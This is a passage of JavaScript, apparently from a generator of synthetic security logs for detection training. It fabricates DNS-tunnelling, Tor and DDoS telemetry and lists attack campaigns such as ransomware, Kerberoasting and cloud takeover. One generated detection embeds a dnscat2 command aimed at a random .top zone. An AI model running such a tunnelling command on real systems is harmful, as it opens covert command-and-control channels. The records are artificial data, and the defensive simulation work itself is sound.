  const zone = `${pick(["cdn", "telemetry", "sync"])}-${hexHash(6)}.top`;
  const out = [];
  for (let i = 0; i < ri(10, 16); i++) {
    out.push(umbrella({ p, wks, domain: `${Buffer.from(hexHash(24)).toString("base64").replace(/[^A-Za-z0-9]/g, "").toLowerCase().slice(0, 48)}.${zone}`, qtype: "16 (TXT)", cats: "Newly Seen Domains" }));
  }
  for (let i = 0; i < ri(8, 12); i++) {
    out.push(panTraffic({ src: NET.wks(), dst: c2, dport: 443, app: "ssl", user: `${DOMAIN.toLowerCase()}\\${p.u}`, bytesOut: ri(300, 900), bytesIn: ri(300, 1400), category: "unknown", dstloc: pick(HOSTILE)[0] }));
  }
  for (let i = 0; i < 3; i++) {
    out.push(panTraffic({ src: NET.wks(), dst: externalIp(), dport: 9001, app: "tor", user: `${DOMAIN.toLowerCase()}\\${p.u}`, bytesOut: ri(2000, 9000), bytesIn: ri(2000, 20000), category: "proxy-avoidance-and-anonymizers", dstloc: pick(HOSTILE)[0] }));
  }
  out.push(suricataAlert(NET.wks(), externalIp(), 9001, 2522014, "ET TOR Known Tor Relay/Router (Not Exit) Node Traffic group 8", "Misc Attack", 2, "allowed", "tls"));
  out.push(suricataAlert(NET.wks(), "10.20.0.10", 53, 2027758, `ET DNS Query for .top Domain - Likely Hostile`, "Potentially Bad Traffic", 2, "allowed", "dns"));
  out.push(falconDetection({ host: wks, user: p.u, name: "Command and Control via DNS", desc: "A process made DNS requests consistent with tunnelling.", sev: 4, file: "dnscat2.exe", cmd: `dnscat2.exe --dns domain=${zone}`, tactic: "Command and Control", technique: "Application Layer Protocol: DNS" }));
  return out;
}

/** DDoS against the storefront: a SYN flood at the branch FortiGate and the edge, an HTTP flood at Cloudflare. */
function campDdos() {
  const out = [];
  const victim = "203.0.113.80";
  for (let i = 0; i < 6; i++) {
    const n = ri(2001, 9000);
    out.push(bsd(185, FGT, `${fortiHead("0720018432", "anomaly", "anomaly", "alert")} severity="critical" srcip=${externalIp()} srccountry="${pick(HOSTILE)[0]}" dstip=${victim} srcintf="wan1" sessionid=0 action="clear_session" proto=6 service="HTTPS" count=${n} attack="tcp_syn_flood" srcport=${ri(1024, 65000)} dstport=443 attackid=100663396 policyid=1 policytype="DoS-policy" ref="http://www.fortinet.com/ids/VID100663396" msg="anomaly: tcp_syn_flood, ${n} > threshold 2000, repeats ${ri(50, 900)} times" crscore=50 craction=4096`));
  }
  for (let i = 0; i < 4; i++) {
    out.push(panThreat({ src: externalIp(), dst: victim, dport: 443, subtype: "flood", threat: "TCP Flood(8501)", severity: "critical", action: "drop", app: "not-applicable", category: "any", srcloc: pick(HOSTILE)[0] }));
  }
  for (let i = 0; i < 6; i++) {
    out.push(cloudflare({ Action: "block", Source: "l7ddos", ClientIP: externalIp(), ClientCountry: pick(HOSTILE)[1].toLowerCase(), ClientRequestMethod: "GET", ClientRequestPath: "/", ClientRequestQuery: `?${hexHash(6)}=${hexHash(8)}`,
      ClientRequestUserAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", RuleID: `ddos-l7-${ri(10000, 99999)}`, Description: "HTTP DDoS attack mitigated by Cloudflare DDoS L7 ruleset", EdgeResponseStatus: 403 }));
  }
  return out;
}

export const ESTATE_CAMPAIGNS = [
  ["phish-to-bec", campPhishToBec, "Phishing to mailbox takeover", "A Proofpoint-delivered lure is clicked; Okta MFA push bombing and Duo denials end in an approval; an Entra risky sign-in; Exchange inbox rule and external forwarding; a CEO-impostor wire request"],
  ["ransomware", campRansomware, "Ransomware", "Malicious attachment, encoded PowerShell and certutil download (Sysmon), Cobalt Strike C2 (PAN-OS, Suricata), LSASS dump (Falcon), PsExec to the file server, shadow copies deleted, files encrypted, log cleared"],
  ["password-spray", campPasswordSpray, "Password spray", "One address fails against 10–12 accounts in Okta, Entra ID and Microsoft 365 with a scripted client, then gets in"],
  ["vpn-brute-force", campVpnBruteForce, "VPN brute force", "Repeated failures against GlobalProtect, FortiGate SSL-VPN and AnyConnect from one address, ending in a session"],
  ["scan-and-exploit", campScanAndExploit, "Perimeter scan and exploitation", "A Palo Alto and ASA deny storm across 14–20 ports, then Log4Shell (PAN-OS threat, Suricata, nginx) and a FortiOS SSL-VPN exploit"],
  ["web-app-attack", campWebAppAttack, "Web application attack", "Cloudflare blocks SQL injection, traversal and XSS from sqlmap; one injection reaches nginx; a web shell is uploaded and opens a reverse shell that Defender for Endpoint flags"],
  ["ad-attack", campAdAttack, "Active Directory attack", "Kerberoasting (RC4 service tickets), DCSync, a new account added to Domain Admins, a service account logging on interactively"],
  ["cloud-takeover", campCloudTakeover, "AWS account takeover", "Root console login without MFA, an admin user with keys, a public S3 bucket, SSH opened to the world, CloudTrail stopped; GuardDuty findings"],
  ["insider-exfil", campInsiderExfil, "Insider data theft", "110–140 SharePoint downloads by one user, large uploads to personal cloud storage (Zscaler), a multi-gigabyte outbound session (PAN-OS)"],
  ["ddos", campDdos, "DDoS", "A SYN flood logged by the FortiGate DoS policy and PAN-OS zone protection, and an HTTP flood mitigated by Cloudflare"],
  ["dns-c2", campDnsC2, "C2 over DNS", "Long encoded TXT lookups to one zone (Umbrella), regular small sessions to one address and a fallback to Tor (PAN-OS, Suricata), a Falcon detection"],
];
